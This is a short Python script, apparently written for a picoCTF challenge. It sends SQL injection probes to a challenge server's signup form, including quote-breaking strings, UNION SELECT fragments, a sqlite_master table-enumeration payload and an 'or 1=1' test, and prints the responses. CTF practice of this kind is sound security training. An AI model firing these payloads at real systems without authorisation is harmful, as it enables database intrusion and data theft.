#!/usr/bin/env python3
import requests

BASE_URL = 'http://crystal-peak.picoctf.net:51020'

# Check if special chars are allowed in username
usernames = [
    "testnormal",
    "test's",
    'test"quote',
    "test' UNION--",
    "test' UNION SELECT--",
    "' UNION SELECT name, NULL, NULL FROM sqlite_master WHERE type='table'--",
    "test or 1=1",
]

for username in usernames:
    r = requests.post(f'{BASE_URL}/signup', 
                      data={'username': username, 'email': f'{username}@t.com', 'password': 'pass'},
                      allow_redirects=False)
    loc = r.headers.get("Location", "(no redirect)")
    print(f"Username: {username!r}")
    print(f"  Status: {r.status_code}, Location: {loc}")
    if r.status_code == 200 and "400" not in r.text:
        # Check if there's an error message
        if "error" in r.text.lower() or "invalid" in r.text.lower() or "bad" in r.text.lower():
            print(f"  Error in response (truncated): {r.text[:200]}")
    print()
